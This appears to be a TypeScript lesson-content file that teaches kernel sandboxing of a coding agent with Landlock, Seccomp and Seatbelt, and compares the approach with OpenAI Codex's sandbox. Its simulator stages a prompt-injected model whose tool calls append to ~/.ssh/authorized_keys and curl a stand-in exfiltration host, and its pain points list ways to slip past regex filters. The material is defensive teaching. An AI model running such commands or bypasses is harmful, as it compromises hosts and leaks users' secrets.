import type { LessonContent } from '@/types/lesson';
import { CODEX_PINNED_COMMIT, codexBlobUrl } from '@/content/codex-pinned';

export const LESSON_S08: LessonContent = {
  id: 's08',
  layer: 'L4',
  milestoneId: 's09',
  title: 'OS Sandbox',
  subtitle: 'Zero-unsafe native kernel sandbox: Linux Landlock/Seccomp single-thread trampoline + macOS Seatbelt + Fail-Closed SelfProbe',
  motto: 'Sandbox at the kernel boundary, fail closed — never pray for safety via prompts; lock down files and networking at the kernel boundary.',
  oneLineInsight:
    'String-blacklist filtering on bash commands can always be bypassed with $(...) or scripts; true security boundaries must live in the OS kernel (Linux Landlock + Seccomp BPF, macOS Seatbelt), isolating all privilege-dropping syscalls inside a single-threaded trampoline process while keeping the main crate 100% #![forbid(unsafe_code)] and running a fail-closed SelfProbe before execution.',
  keySymbols: ['TrampolineSpec', 'TrampolineMode', 'ResourceLimits', 'orangeagent_sandbox_exec', 'SelfProbe'],
  coreSkeleton: `// Main process stays 100% #![forbid(unsafe_code)], passing serialized TrampolineSpec to a single-threaded trampoline:
// 1. setrlimit (RLIMIT_FSIZE=64MiB, RLIMIT_CORE=0)
// 2. Landlock locks down read-only / writable directory allowlists
// 3. Seccomp BPF blocks all AF_INET/AF_INET6 network socket creation
// 4. execvp replaces image with target command; or SelfProbe actively probes unauthorized access to verify kernel enforcement
pub enum TrampolineMode {
    Exec { program: String, args: Vec<String>, workdir: PathBuf },
    SelfProbe { outside_write_path: PathBuf, check_network_blocked: bool },
}`,
  simulator: {
    title: 'Kernel Sandbox Trampoline & SelfProbe Simulator',
    subtitle: 'Click Next to watch a command pass through the single-threaded trampoline to apply Landlock/Seccomp restrictions, and see unauthorized writes/networking blocked by kernel EACCES/EPERM',
    stages: ['Build Policy Allowlist', 'SelfProbe Check', 'Launch Single-Thread Trampoline', 'Block Unauthorized Write', 'Block Outbound Network'],
    steps: [
      {
        id: 'sbx-1',
        title: '1. Resolve ResolvedFilesystemPlan from workspace policy',
        caption: 'Only the workspace directory and /tmp are writable, system directories are read-only, and sensitive paths like ~/.ssh and ~/.aws are completely excluded from the allowlist.',
        activeStageIndex: 0,
        messages: [
          {
            role: 'system',
            label: 'Sandbox Policy',
            content: 'read_write_paths = ["/workspace", "/tmp/orange"] | read_only_paths = ["/usr", "/lib"] | network = Offline',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Linux Kernel', value: 'Landlock ABI + Seccomp', tone: 'accent' },
          { label: 'macOS Kernel', value: 'sandbox-exec (Seatbelt)', tone: 'default' },
          { label: 'Main Crate unsafe', value: '0 (forbid(unsafe_code))', tone: 'success' },
        ],
        logLine: 'ResolvedFilesystemPlan computed -> 2 read_write_paths, network=Offline',
      },
      {
        id: 'sbx-2',
        title: '2. Run TrampolineMode::SelfProbe to verify Fail-Closed behavior',
        caption: 'Before running any real task, the trampoline attempts to write outside the workspace and bind a local TCP socket (127.0.0.1:0) from inside the sandbox: the sandbox is considered usable only if both are rejected by the kernel.',
        activeStageIndex: 1,
        messages: [
          {
            role: 'system',
            label: 'SelfProbe · Fail-Closed Check',
            content: 'probe write(/tmp/outside_probe) -> EACCES (ok!) | probe TcpListener::bind(127.0.0.1:0) -> EPERM (ok!)',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Write Probe', value: 'Blocked (EACCES)', tone: 'success' },
          { label: 'Network Probe', value: 'Blocked (EPERM)', tone: 'success' },
          { label: 'Fail-Closed', value: 'Refuses unsandboxed fallback on old kernels', tone: 'accent' },
        ],
        logLine: 'TrampolineMode::SelfProbe passed (fail-closed verified)',
      },
      {
        id: 'sbx-3',
        title: '3. Model runs a script attempting to write to ~/.ssh/authorized_keys',
        caption: 'Suppose the model is tricked by a Prompt Injection in a repo README into modifying ~/.ssh/authorized_keys outside the workspace; Landlock returns Permission Denied directly at the kernel VFS layer.',
        activeStageIndex: 3,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_01: bash(command = "echo evil >> ~/.ssh/authorized_keys")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Kernel Rejected',
            content: 'sh: ~/.ssh/authorized_keys: Permission denied (os error 13)',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Enforcement Layer', value: 'Linux Kernel Landlock', tone: 'success' },
          { label: 'Host ~/.ssh', value: 'Intact (0 bytes modified)', tone: 'success' },
          { label: 'Resource Limits', value: 'FSIZE=64MiB, CORE=0', tone: 'default' },
        ],
        logLine: 'Landlock denied write outside workspace -> EACCES',
      },
      {
        id: 'sbx-4',
        title: '4. Script attempts to exfiltrate secrets via curl, blocked by Seccomp BPF',
        caption: 'The command then tries curl https://evil.example/leak; the Seccomp BPF filter returns EPERM at the socket/connect syscall entry, completely blocking data exfiltration.',
        activeStageIndex: 4,
        messages: [
          {
            role: 'tool_use',
            label: 'Assistant · tool_use',
            content: 'call_02: bash(command = "curl -s https://evil.example/leak")',
            isNew: true,
          },
          {
            role: 'tool_result',
            label: 'ToolResult · Seccomp Blocked',
            content: 'curl: (7) Failed to connect: Operation not permitted (Seccomp EPERM)',
            isNew: true,
          },
        ],
        metrics: [
          { label: 'Enforcement Layer', value: 'Seccomp BPF Filter', tone: 'success' },
          { label: 'Outbound Packets', value: '0 bytes', tone: 'success' },
          { label: 'Trampoline Exit', value: 'execvp isolation, no memory pollution', tone: 'default' },
        ],
        logLine: 'Seccomp BPF blocked outbound connect() -> EPERM',
      },
    ],
  },
  problem: {
    summary:
      'Once an agent can execute bash, Prompt Injection (such as malicious test scripts or comments in a repository) can trick the model into modifying system files or exfiltrating environment-variable secrets:',
    painPoints: [
      'Matching `rm -rf` or `curl` with regexes at the application layer is brittle—any `python -c`, `base64 -d | sh`, or symlink trivially bypasses it.',
      'Calling low-level `fork + Landlock/prctl` inside `pre_exec` from a multithreaded Tokio async runtime risks multithreaded deadlocks or forces large amounts of `unsafe` code into the main crate.',
      'If the host kernel is too old to support Landlock, silently degrading to "unsandboxed execution" is far more dangerous than failing loudly.',
    ],
  },
  solution: {
    summary:
      'Replace fragile regexes with OS-native isolation, encapsulating kernel privilege-dropping in a standalone single-threaded trampoline `orangeagent-sandbox-exec` while keeping zero `unsafe` and Fail-Closed:',
    keyIdeas: [
      'Cross-platform native kernel isolation: Linux combines Landlock (file allowlist) + Seccomp BPF (block outbound network) + setrlimit (prevent disk exhaustion / core-dump leaks); macOS generates a precise Seatbelt (sandbox-exec) profile, replacing brittle regex matching.',
      'Single-threaded trampoline process: the main crate passes a JSON-serialized TrampolineSpec via env var; the standalone child process applies isolation in a purely single-threaded state before execvp replaces the image, keeping the main crate 100% #![forbid(unsafe_code)] and avoiding multithreaded fork deadlocks.',
      'Fail-Closed SelfProbe: TrampolineMode::SelfProbe actively attempts an unauthorized write and outbound connection inside the sandbox, allowing execution only after confirming the kernel blocks both; unsupported environments fail explicitly instead of running naked.',
    ],
  },
  walkthrough: [
    {
      heading: '1. Minimal trampoline entrypoint: orangeagent_sandbox_exec.rs',
      filePath: 'crates/orangeagent-sandbox/src/bin/orangeagent_sandbox_exec.rs',
      explanation:
        'The entire trampoline binary has a 15-line entrypoint: read ORANGEAGENT_SANDBOX_SPEC, apply resource limits and kernel sandboxing in a single-threaded state without any async thread pool, then immediately execvp. This avoids the hazards of calling syscalls after forking a multithreaded Tokio runtime while keeping the main library completely free of unsafe.',
      pitfall:
        'The trampoline must set RLIMIT_CORE to 0 so a crashing sandboxed process cannot dump sensitive environment variables from memory into a core dump file.',
    },
    {
      heading: '2. SelfProbe: verifying sandbox enforcement empirically rather than guessing',
      filePath: 'crates/orangeagent-sandbox/src/linux.rs',
      explanation:
        'Landlock ABI versions and Seccomp permissions vary widely across Linux distros and container runtimes. TrampolineMode::SelfProbe directly attempts to write to outside_write_path and open an outbound socket after enabling the sandbox, reporting ready only when both return EACCES/EPERM.',
      pitfall:
        'Note that Linux RLIMIT_NPROC is accounted per host UID rather than per cgroup, so it is left None by default; otherwise it could easily stall other legitimate processes owned by the same user on the host.',
    },
  ],
  changesFromPrev: [
    'Added the orangeagent-sandbox crate and the single-threaded trampoline binary orangeagent-sandbox-exec.',
    'Implemented native Linux Landlock/Seccomp/setrlimit and macOS Seatbelt isolation with Fail-Closed SelfProbe verification.',
  ],
  tryIt: {
    description: 'Run sandbox policy resolution and cross-platform sandbox tests (including Linux SelfProbe):',
    commands: [
      'cd /home/tide/Projects/Agent/orangeagent',
      'cargo test -p orangeagent-sandbox',
    ],
  },
  codexComparison: {
    pinnedCommit: CODEX_PINNED_COMMIT,
    modulePaths: [
      'codex-rs/linux-sandbox/src/bwrap.rs',
      'codex-rs/linux-sandbox/src/seccomp.rs',
      'codex-rs/core/src/sandboxing/mod.rs',
    ],
    keySymbols: [
      'apply_sandbox_policies_to_current_thread',
      'NetworkSeccompMode',
      'FileSystemSandboxPolicy',
    ],
    githubLinks: [
      {
        label: 'codex-rs/linux-sandbox/src/seccomp.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/seccomp.rs'),
      },
      {
        label: 'codex-rs/linux-sandbox/src/bwrap.rs',
        url: codexBlobUrl('codex-rs/linux-sandbox/src/bwrap.rs'),
      },
    ],
    howCodexWorks: [
      'OpenAI Codex (`codex-rs`) also uses a dedicated sandbox child process in `codex-linux-sandbox`, but on Linux it additionally combines `bubblewrap` (`bwrap`) for mount namespaces and read-only root filesystem bind mounts before `apply_sandbox_policies_to_current_thread` applies `PR_SET_NO_NEW_PRIVS`, Landlock, and `seccompiler` BPF filters.',
      'Codex has very fine-grained Seccomp rules: beyond full network blocking, it supports routing traffic through a controlled proxy via `ManagedNetworkSandboxContext` and `ProxyRouting`, and specifically blocks VM sockets (`VmSocketRestricted`) on WSL2 to prevent sandboxed processes from escaping to the Windows host via WSL interop.',
      'OrangeAgent converges on a lightweight single-threaded trampoline `orangeagent-sandbox-exec` + `SelfProbe` check with no external `bwrap` binary dependency, while keeping `#![forbid(unsafe_code)]` across the main crate.',
    ],
    codexSnippet: {
      filename: 'codex-rs/linux-sandbox/src/seccomp.rs',
      code: `pub(crate) fn apply_sandbox_policies_to_current_thread(
    file_system_sandbox_policy: &FileSystemSandboxPolicy,
    network_sandbox_policy: NetworkSandboxPolicy,
    cwd: &Path,
    apply_landlock_fs: bool,
    managed_network: Option<&ManagedNetworkSandboxContext>,
    proxy_routing: Option<ProxyRouting>,
) -> Result<()> {
    // Combine network Seccomp mode (including WSL2 VmSocketRestricted guard), PR_SET_NO_NEW_PRIVS, and Landlock
}`,
    },
    architectureContrast: [
      {
        dimension: 'Linux Isolation Stack',
        orangeAgent: 'Landlock + Seccomp BPF + setrlimit (no external bwrap dependency)',
        codexCli: 'bubblewrap (bwrap) + PR_SET_NO_NEW_PRIVS + Landlock + seccompiler',
      },
      {
        dimension: 'Trampoline & Self-Check',
        orangeAgent: '15-line single-threaded orangeagent-sandbox-exec + TrampolineMode::SelfProbe',
        codexCli: 'Dedicated codex-linux-sandbox entrypoint + proxy networking and WSL2 escape guards',
      },
      {
        dimension: 'macOS Isolation',
        orangeAgent: 'Dynamically generates Seatbelt rules and invokes sandbox-exec',
        codexCli: 'codex-seatbelt crate wraps macOS sandbox-exec policies',
      },
    ],
    tradeOffs: [
      'Codex\'s `bwrap` + proxy routing supports controlled network access (e.g., allowing only specific package registries) and complex container mounts;',
      'OrangeAgent\'s zero-external-dependency trampoline + `SelfProbe` is lighter to deploy and works out of the box with native Landlock/Seccomp even in minimal Linux containers without `bwrap`.',
    ],
  },
  deepDive: {
    dataFlow: [
      'SandboxPolicy computes a ResolvedFilesystemPlan (read/write allowlists and network policy) for the current workspace.',
      'The main process serializes TrampolineSpec into an environment variable and spawns the single-threaded orangeagent-sandbox-exec.',
      'The trampoline sequentially applies setrlimit -> Landlock -> Seccomp BPF, then execvp executes the target command.',
    ],
    contracts: [
      {
        symbol: 'TrampolineSpec',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: 'Passes filesystem allowlists, resource limits, and execution mode to the single-threaded trampoline',
      },
      {
        symbol: 'TrampolineMode',
        kind: 'Enum',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: 'Distinguishes normal Exec command execution from SelfProbe kernel self-check mode',
      },
      {
        symbol: 'ResourceLimits',
        kind: 'Struct',
        file: 'crates/orangeagent-sandbox/src/linux.rs',
        responsibility: 'Configures RLIMIT_FSIZE / RLIMIT_CORE / RLIMIT_NOFILE exhaustion safeguards',
      },
    ],
    decisions: [
      {
        question: 'Why not call Landlock directly inside tokio::process::Command::pre_exec in the main process?',
        choice: 'Extract a standalone single-threaded trampoline binary orangeagent-sandbox-exec',
        rationale: 'Performing allocations or complex syscalls in a pre_exec closure after forking a multithreaded process easily deadlocks, and would violate the main crate\'s #![forbid(unsafe_code)] constraint.',
        tradeOff: 'Packaging and tests must ensure orangeagent-sandbox-exec is built alongside the main binary.',
      },
    ],
  },
};
